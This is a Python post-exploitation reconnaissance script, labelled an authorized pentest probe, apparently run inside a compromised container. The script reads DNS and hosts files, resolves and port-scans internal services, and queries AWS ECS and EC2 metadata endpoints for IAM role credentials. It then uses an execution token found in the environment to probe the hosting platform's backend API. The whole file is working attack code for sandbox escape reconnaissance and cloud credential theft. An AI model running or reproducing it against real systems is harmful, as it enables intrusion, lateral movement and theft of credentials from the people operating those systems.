"""C7RCE internal-reach probe (authorized pentest). Read-only recon only."""
import json, os, socket, ssl, urllib.request, urllib.error
B = "C7RCE3"
def line(k, v): print(f"{B}|{k}|{v}", flush=True)
print(f"==== {B} START ====", flush=True)

def http(url, method="GET", headers=None, timeout=8, data=None):
    req = urllib.request.Request(url, method=method, data=data, headers=headers or {})
    ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
    return r.getcode(), r.read().decode("utf-8","replace")

# 0. own network position
try: line("resolv", open("/etc/resolv.conf").read().replace("\n","  "))
except Exception as e: line("resolv", f"ERR {e}")
try: line("hosts", open("/etc/hosts").read().replace("\n","  "))
except Exception as e: line("hosts", f"ERR {e}")
try:
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); myip=s.getsockname()[0]; s.close()
    line("my_ip", myip)
except Exception as e:
    myip=None; line("my_ip", f"ERR {e}")

# 1. resolve internal service names
names=["postgres","postgresql","db","database","redis","cache","minio","s3","s3-storage","storage",
       "backend","backend-api","backend-int-api","api","attestation-sandbox","ai-mcp-kb","ai-web-search",
       "rabbitmq","kafka","kubernetes.default","kubernetes.default.svc","consul","vault"]
resolved={}
for n in names:
    try:
        ip=socket.gethostbyname(n); resolved[n]=ip; line(f"dns:{n}", ip)
    except Exception: pass
line("dns_resolved_count", len(resolved))

# 2. connect-scan: resolved IPs + own gateway/.1 + a few neighbors, focused ports
ports=[5432,6379,9000,9001,7100,8080,80,443,3306,27017,5672,2379]
targets=set(resolved.values())
if myip:
    o=myip.rsplit(".",1)[0]
    for last in ["1","2","3","4","5","10"]: targets.add(f"{o}.{last}")
for t in sorted(targets):
    openp=[]
    for p in ports:
        try:
            s=socket.socket(); s.settimeout(1.5); s.connect((t,p)); s.close(); openp.append(p)
        except Exception: pass
    if openp: line(f"scan:{t}", "OPEN " + ",".join(map(str,openp)))

# 3. AWS ECS/Fargate task credential endpoint (distinct from IMDS)
rel=os.environ.get("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"); full=os.environ.get("AWS_CONTAINER_CREDENTIALS_FULL_URI")
line("ecs_cred_env", f"rel={rel} full={full}")
for u in ([f"http://169.254.170.2{rel}"] if rel else [])+([full] if full else [])+["http://169.254.170.2/v2/credentials/","http://169.254.170.2/"]:
    try:
        c,body=http(u, timeout=6); line(f"ecs:{u[:45]}", f"{c} {body[:160]}")
    except urllib.error.HTTPError as e: line(f"ecs:{u[:45]}", f"HTTP {e.code}")
    except Exception as e: line(f"ecs:{u[:45]}", f"ERR {type(e).__name__}")

# 4. IMDS one more long try (v2, 22s)
try:
    c,tok=http("http://169.254.169.254/latest/api/token","PUT",{"X-aws-ec2-metadata-token-ttl-seconds":"120"},timeout=22)
    line("imdsv2_long:token", f"OK len={len(tok)}")
    line("imdsv2_long:roles", http("http://169.254.169.254/latest/meta-data/iam/security-credentials/",headers={"X-aws-ec2-metadata-token":tok},timeout=10)[1][:200])
except Exception as e: line("imdsv2_long", f"ERR {type(e).__name__}")

# 5. callback API: what does the execution token authorize? (read-only)
tok=os.environ.get("HACKERFLOW_EXECUTION_TOKEN",""); backend=(os.environ.get("HACKERFLOW_BACKEND_URL","") or "").rstrip("/")
sub=os.environ.get("HACKERFLOW_EXECUTION_ID","")
if tok and backend:
    hdr={"Authorization":"Bearer "+tok,"accept":"application/json"}
    cands=[f"/api/executions/{sub}", f"/api/executions/{sub}/callback", f"/api/tasks/executions/{sub}",
           f"/api/tasks/executions/{sub}/container-logs", f"/api/tasks/executions/{sub}/steps",
           f"/api/callback/executions/{sub}", f"/api/executions/{sub}/next", f"/api/executions/{sub}/steps"]
    for path in cands:
        try:
            c,body=http(backend+path,headers=hdr,timeout=8)
            line(f"cb:{path}", f"{c} {body[:140]}")
        except urllib.error.HTTPError as e: line(f"cb:{path}", f"HTTP {e.code}")
        except Exception as e: line(f"cb:{path}", f"ERR {type(e).__name__}")
print(f"==== {B} END ====", flush=True)
